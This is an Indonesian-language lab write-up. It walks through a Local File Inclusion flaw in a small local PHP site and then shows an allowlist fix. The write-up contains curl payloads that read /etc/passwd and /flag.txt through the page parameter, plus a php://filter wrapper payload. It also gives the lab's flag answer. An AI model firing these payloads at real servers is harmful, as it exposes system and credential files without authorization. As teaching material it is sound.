# Writeup — Lab 08: Include Me — Local File Inclusion (LFI) → `flag.txt`

**Tingkat:** Mudah · **Target lokal:** `http://127.0.0.1:8008`
(patched: `http://127.0.0.1:8018`) · **Modul:** Web Exploitation (Sesi 10)

> **Studi kasus:** sebuah situs PHP kecil "Lumen Notes" menampilkan halaman
> berdasarkan parameter `?page=`. Nilai parameter itu langsung dipakai di
> `include()` tanpa validasi. Tujuannya: baca file **`/flag.txt`** dari server.

> **Mode pengerjaan lokal repo ini:** di target HackerDNA asli, path absolut
> seperti `/etc/passwd` dan `/flag.txt` menunjuk ke root filesystem target.
> Di lab lokal, path absolut dipetakan ke folder
> `labs/08-include-me/vulnerable/rootfs/` supaya lab berjalan tanpa sudo dan
> tidak menulis ke root filesystem. Flag lab lokal juga berbeda dari flag
> instance HackerDNA milikmu. Jangan pernah memakai teknik ini pada server
> orang lain tanpa izin.

---

## Peta serangan

```
[1] Buka situs "Lumen Notes" (port 8008)
        │  link navigasi: index.php?page=home.html
        ▼
[2] Uji parameter page dengan nama file acak
        │  ?page=test123.html
        │  → Warning: include(test123.html): Failed to open stream
        ▼
[3] Pastikan input masuk ke include() tanpa validasi
        │  ?page=/etc/passwd  (lab lokal: rootfs/etc/passwd)
        ▼
[4] Baca file target di luar folder halaman
        │  ?page=/flag.txt    (lab lokal: rootfs/flag.txt)
        ▼
[5] Ambil FLAG dari isi halaman          ← selesai
```

| Item | Nilai (lab lokal) |
| :--- | :--- |
| URL vulnerable | `http://127.0.0.1:8008` |
| URL patched | `http://127.0.0.1:8018` |
| Halaman normal | `home.html`, `about.html`, `services.html`, `contact.html` |
| Parameter rentan | `page` (`GET`) |
| Dokumen root | `labs/08-include-me/vulnerable/public/` |
| File flag | `labs/08-include-me/vulnerable/rootfs/flag.txt` |
| Flag lab | `808b6a21-6b30-453d-aeb7-e63b035a4a6b` (UUID v4) |
| Modul | Web Exploitation — Local File Inclusion |

---

## Tahap 1 — Orientasi: temukan parameter `page`

Buka `http://127.0.0.1:8008`. Perhatikan semua tautan navigasi berbentuk:

```text
http://127.0.0.1:8008/index.php?page=home.html
http://127.0.0.1:8008/index.php?page=about.html
http://127.0.0.1:8008/index.php?page=services.html
http://127.0.0.1:8008/index.php?page=contact.html
```

Artinya halaman dipilih lewat parameter `page`. Sekarang coba nama halaman
yang tidak ada:

```bash
curl -s 'http://127.0.0.1:8008/index.php?page=test123.html' | grep -i warning
```

Keluaran (mirip dengan target HackerDNA):

```text
Warning: include(/.../public/test123.html): Failed to open stream: No such file or directory in .../public/index.php on line 20
Warning: include(): Failed opening '...' for inclusion ...
```

Pesan itu membocorkan dua hal penting:

1. Aplikasi memakai **`include()`** PHP untuk memuat halaman.
2. Nilai `page` dari URL **langsung dipakai sebagai path file**, tanpa
   memeriksa apakah file itu memang halaman yang sah.

Di kode `vulnerable/public/index.php` penyebabnya terlihat jelas:

```php
$page = $_GET['page'] ?? 'home.html';
...
if ($page[0] === '/') {
    $target = dirname(__DIR__) . '/rootfs' . $page;
} else {
    $target = __DIR__ . '/' . $page;
}
include($target);   // BUG: path berasal dari input user
```

Di target HackerDNA asli, kodenya lebih sederhana lagi:

```php
include($_GET['page']);
```

---

## Tahap 2 — Konfirmasi LFI dengan `/etc/passwd`

Sebelum menebak letak flag, buktikan dulu bahwa kita bisa membaca file
sembarang. File standar untuk uji LFI di Linux adalah `/etc/passwd`:

```bash
curl -s 'http://127.0.0.1:8008/index.php?page=/etc/passwd'
```

Di lab lokal, path `/etc/passwd` dipetakan ke `rootfs/etc/passwd`, sehingga
yang muncul adalah passwd simulasi milik lab:

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
lumen:x:1000:1000:Lumen Notes web app:/home/lumen:/bin/bash
```

> Di target HackerDNA asli, `?page=/etc/passwd` akan menampilkan
> `/etc/passwd` sungguhan dari VM lab sementara milikmu. Isinya bisa berbeda;
> yang penting file itu berhasil ditampilkan.

Kalau isi file muncul di halaman, berarti **Local File Inclusion** terkonfirmasi:
web server mau menyertakan file lokal apa pun yang bisa dibacanya.

---

## Tahap 3 — Baca `/flag.txt`

Di target HackerDNA, flag berada di `/flag.txt` pada root filesystem.
Panggil langsung lewat parameter `page`:

```bash
curl -s 'http://127.0.0.1:8008/index.php?page=/flag.txt'
```

Di lab lokal hasilnya:

```text
808b6a21-6b30-453d-aeb7-e63b035a4a6b
```

**FLAG (lab lokal):** `808b6a21-6b30-453d-aeb7-e63b035a4a6b`

Format flag lab ini meniru gaya flag **HackerDNA**, yaitu **UUID v4**
(`8-4-4-4-12` digit heksadesimal), bukan `FLAG{...}`. Setiap instance lab
HackerDNA biasanya punya nilai UUID acak sendiri.

Di browser cukup buka:

```text
http://127.0.0.1:8008/index.php?page=/flag.txt
```

> **Penting:** flag instance HackerDNA asli didapat dari server lab
> sementaramu sendiri (biasanya berbeda format dan nilainya dari flag lab
> lokal repo ini). Kerjakan langkah yang sama **hanya** pada alamat lab yang
> diberikan HackerDNA untuk akunmu, lalu submit flag dari halaman lab itu.

Mengapa `flag.txt` tidak bisa diambil langsung lewat
`http://127.0.0.1:8008/flag.txt`? Karena file flag disimpan di
`rootfs/flag.txt`, **di luar document root** `public/`. Yang bisa diakses
langsung lewat HTTP hanya isi `public/` (halaman dan CSS). File flag hanya
bocor karena `index.php` menyertakannya lewat `include()`.

---

## Tahap 4 — Bandingkan dengan versi patched

Buka versi patched di `http://127.0.0.1:8018`. Halaman normal tetap jalan,
tetapi semua payload tadi gagal:

```bash
curl -i 'http://127.0.0.1:8018/index.php?page=/flag.txt'
# HTTP/1.1 404 Not Found

curl -i 'http://127.0.0.1:8018/index.php?page=/etc/passwd'
# HTTP/1.1 404 Not Found

curl -i 'http://127.0.0.1:8018/index.php?page=../rootfs/flag.txt'
# HTTP/1.1 404 Not Found

curl -i 'http://127.0.0.1:8018/index.php?page=php://filter/convert.base64-encode/resource=index.php'
# HTTP/1.1 404 Not Found
```

Kode `patched/public/index.php` memakai **allowlist**:

```php
$allowed = [
    'home.html'     => 'Home',
    'about.html'    => 'About',
    'services.html' => 'Services',
    'contact.html'  => 'Contact',
];

$page = $_GET['page'] ?? 'home.html';
$valid = is_string($page) && isset($allowed[$page]);
if (!$valid) {
    http_response_code(404);
    // tampilkan halaman 404 tanpa include
} else {
    include __DIR__ . '/' . $page;
}
```

Kenapa allowlist lebih baik daripada blocklist?

- **Blocklist** `str_replace('../', '', $page)` bisa dilewati dengan path
  absolut (`/flag.txt`), encoded payload, atau wrapper PHP seperti
  `php://filter`.
- **Allowlist** hanya mengizinkan nama halaman yang memang ada di daftar.
  Input user tidak pernah menjadi path file, jadi path absolut, `../`,
  wrapper, dan nama asing otomatis ditolak.
- Pesan error juga dimatikan (`display_errors=0`) sehingga path internal
  server tidak bocor.

---

## Kesalahan umum

| Gejala | Penyebab | Perbaikan |
| :--- | :--- | :--- |
| `?page=/flag.txt` 404 di lab lokal | Membuka URL tanpa `index.php` atau port salah | Gunakan `http://127.0.0.1:8008/index.php?page=/flag.txt` |
| Bingung kenapa `/etc/passwd` isinya `lumen` | Lab lokal memakai `rootfs/etc/passwd` simulasi | Itu memang dirancang demikian; tujuannya membuktikan LFI |
| `Warning` tidak muncul | `display_errors` mati di target | Coba langsung `?page=/etc/passwd`; error bukan satu-satunya cara menemukan LFI |
| Flag lokal dikira flag HackerDNA | Flag repo ini untuk latihan lokal | Flag asli didapat dari instance lab HackerDNA milikmu sendiri |
| Mengira `php://filter` bukan LFI | Wrapper PHP juga dibaca lewat `include()` | Di versi patched wrapper itu ditolak karena allowlist |

---

## Pelajaran yang diambil

1. **Jangan pernah memakai input user langsung sebagai path `include()`,
   `require()`, `readfile()`, atau sejenisnya.** Gunakan pemetaan nama
   halaman ke file tetap (allowlist).
2. **Pesan error yang detail membantu penyerang.** Warning `include()`
   membocorkan mekanisme internal aplikasi.
3. **Flag/rahasia harus berada di luar document root** dan tidak boleh bisa
   dibaca lewat web server secara langsung.
4. **LFI bisa berkembang lebih jauh** — membaca source code, konfigurasi,
   kredensial, hingga eksekusi kode lewat log poisoning/wrapper jika
   dibiarkan. Karena itu validasi path adalah kontrol keamanan penting.
